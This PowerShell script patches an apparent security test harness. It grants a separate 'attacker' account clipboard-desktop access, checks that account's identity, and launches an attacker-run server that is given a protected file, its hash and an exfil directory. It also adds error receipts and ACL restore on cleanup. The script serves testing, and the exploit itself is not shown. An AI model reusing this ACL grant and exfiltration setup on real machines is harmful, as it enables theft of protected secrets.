[CmdletBinding()]
param(
  [Parameter(Mandatory=$true)][string]$RunPath
)

$ErrorActionPreference = 'Stop'
$RunPath = [IO.Path]::GetFullPath($RunPath)
$payloadRoot = Split-Path -Parent $RunPath
$runText = (Get-Content -LiteralPath $RunPath -Raw).Replace("`r`n","`n")

$desktopHelperSource = Join-Path $PSScriptRoot 'grant-wpf-clipboard-desktop.ps1'
$desktopHelperTarget = Join-Path $payloadRoot 'grant-wpf-clipboard-desktop.ps1'
Copy-Item -LiteralPath $desktopHelperSource -Destination $desktopHelperTarget -Force

$sinkSourcePath = Join-Path $payloadRoot 'NtlmProtectedSink.cs'
$sinkSource = (Get-Content -LiteralPath $sinkSourcePath -Raw).Replace("`r`n","`n")
$mainAnchor = @(
  '    private static int Main(string[] args)'
  '    {'
  '        try'
  '        {'
) -join "`n"
$mainReplacement = @(
  '    private static int Main(string[] args)'
  '    {'
  '        string? fatalPath = null;'
  '        for (int index = 0; index + 1 < args.Length; index++)'
  '        {'
  '            if (string.Equals(args[index], "--fatal", StringComparison.OrdinalIgnoreCase))'
  '            {'
  '                fatalPath = Path.GetFullPath(args[index + 1]);'
  '                break;'
  '            }'
  '        }'
  '        try'
  '        {'
) -join "`n"
if (-not $sinkSource.Contains($mainAnchor)) { throw 'sink Main patch anchor missing' }
$sinkSource = $sinkSource.Replace($mainAnchor,$mainReplacement)

$oldCatch = @(
  '        catch (Exception ex)'
  '        {'
  '            Console.Error.WriteLine(ex);'
  '            return 1;'
  '        }'
) -join "`n"
$newCatch = @(
  '        catch (Exception ex)'
  '        {'
  '            Console.Error.WriteLine(ex);'
  '            if (!string.IsNullOrWhiteSpace(fatalPath))'
  '            {'
  '                try'
  '                {'
  '                    Directory.CreateDirectory(Path.GetDirectoryName(fatalPath)!);'
  '                    File.WriteAllText(fatalPath, ex.ToString() + Environment.NewLine, new UTF8Encoding(false));'
  '                }'
  '                catch { }'
  '            }'
  '            return 1;'
  '        }'
) -join "`n"
if (-not $sinkSource.Contains($oldCatch)) { throw 'sink fatal-receipt patch anchor missing' }
$sinkSource = $sinkSource.Replace($oldCatch,$newCatch)
Set-Content -LiteralPath $sinkSourcePath -Value $sinkSource -Encoding utf8NoBOM

$attackerSidAnchor = "  `$attackerSid=([Security.Principal.NTAccount]`$attackerAccount).Translate([Security.Principal.SecurityIdentifier]).Value"
$attackerSidReplacement = @(
  $attackerSidAnchor
  "  `$desktopHelper=Join-Path `$root 'grant-wpf-clipboard-desktop.ps1'"
  "  `$desktopReceipt=Join-Path `$evidence 'desktop-acl-receipt.json'"
  "  & `$desktopHelper -Action Grant -Sid `$attackerSid -ReceiptPath `$desktopReceipt | Set-Content (Join-Path `$evidence 'desktop-acl-grant.json') -Encoding utf8NoBOM"
  "  if(`$LASTEXITCODE -ne 0){ throw 'minimal clipboard desktop ACL grant failed' }"
) -join "`n"
if (-not $runText.Contains($attackerSidAnchor)) { throw 'attacker SID desktop grant anchor missing' }
$runText = $runText.Replace($attackerSidAnchor,$attackerSidReplacement)

$oldServer = @(
  "  `$harness=Join-Path `$shared 'Harness\Harness.exe'"
  "  `$sink=Join-Path `$shared 'NtlmProtectedSink\NtlmProtectedSink.exe'"
  "  `$ready=Join-Path `$shared 'server-ready.json'"
  "  `$serverLog=Join-Path `$shared 'server-requests.jsonl'"
  "  & `$harness user-launch --user `$attacker --domain `$env:COMPUTERNAME --password `$password --receipt `$serverLaunch --wait false --exe `$sink -- --prefix `$prefix --protected `$protectedFile --protected-sha256 `$secretHash --cursor `$cursor --ready `$ready --log `$serverLog --exfil-dir `$exfil"
  "  if(`$LASTEXITCODE -ne 0){ throw 'attacker server launch failed' }"
  "  Wait-File `$ready 20"
  "  Copy-Item `$ready (Join-Path `$evidence 'server-ready.json')"
) -join "`n"

$newServer = @(
  "  `$harness=Join-Path `$shared 'Harness\Harness.exe'"
  "  `$sink=Join-Path `$shared 'NtlmProtectedSink\NtlmProtectedSink.exe'"
  "  `$ready=Join-Path `$shared 'server-ready.json'"
  "  `$serverLog=Join-Path `$shared 'server-requests.jsonl'"
  "  `$serverFatal=Join-Path `$shared 'server-fatal.txt'"
  "  `$identityOut=Join-Path `$shared 'attacker-identity.json'"
  "  & `$harness user-launch --user `$attacker --domain `$env:COMPUTERNAME --password `$password --receipt (Join-Path `$evidence 'attacker-identity-launch.json') --wait true --exe `$harness -- identity --out `$identityOut"
  "  if(`$LASTEXITCODE -ne 0){ throw 'attacker apphost identity preflight failed' }"
  "  Copy-Item `$identityOut (Join-Path `$evidence 'attacker-identity.json')"
  "  `$identityReceipt=Get-Content `$identityOut -Raw | ConvertFrom-Json"
  "  if(`$identityReceipt.sid -ne `$attackerSid){ throw 'attacker apphost identity SID mismatch' }"
  "  & `$harness user-launch --user `$attacker --domain `$env:COMPUTERNAME --password `$password --receipt `$serverLaunch --wait false --exe `$sink -- --prefix `$prefix --protected `$protectedFile --protected-sha256 `$secretHash --cursor `$cursor --ready `$ready --log `$serverLog --exfil-dir `$exfil --fatal `$serverFatal"
  "  if(`$LASTEXITCODE -ne 0){ throw 'attacker server launch failed' }"
  "  `$serverDeadline=[DateTime]::UtcNow.AddSeconds(20)"
  "  while(-not(Test-Path `$ready) -and [DateTime]::UtcNow -lt `$serverDeadline){ Start-Sleep -Milliseconds 250 }"
  "  if(-not(Test-Path `$ready)){"
  "    if(Test-Path `$serverFatal){ Copy-Item `$serverFatal `$evidence -Force }"
  "    throw 'attacker server did not become ready; fatal receipt preserved when available'"
  "  }"
  "  Copy-Item `$ready (Join-Path `$evidence 'server-ready.json')"
) -join "`n"

if (-not $runText.Contains($oldServer)) { throw 'attacker server launch patch anchor missing' }
$runText = $runText.Replace($oldServer,$newServer)

$cleanupAnchor = "  if(`$attacker){ Remove-LocalUser -Name `$attacker -ErrorAction SilentlyContinue; 'Remove-LocalUser attempted' | Set-Content (Join-Path `$evidence 'net-user-delete.txt') }"
$cleanupReplacement = @(
  "  if(`$desktopReceipt -and (Test-Path `$desktopReceipt)){"
  "    & `$desktopHelper -Action Restore -ReceiptPath `$desktopReceipt | Set-Content (Join-Path `$evidence 'desktop-acl-restore.json') -Encoding utf8NoBOM"
  "    if(`$LASTEXITCODE -ne 0){ throw 'clipboard desktop ACL restore failed' }"
  "  }"
  $cleanupAnchor
) -join "`n"
if (-not $runText.Contains($cleanupAnchor)) { throw 'desktop ACL restore anchor missing' }
$runText = $runText.Replace($cleanupAnchor,$cleanupReplacement)

Set-Content -LiteralPath $RunPath -Value $runText -Encoding utf8NoBOM
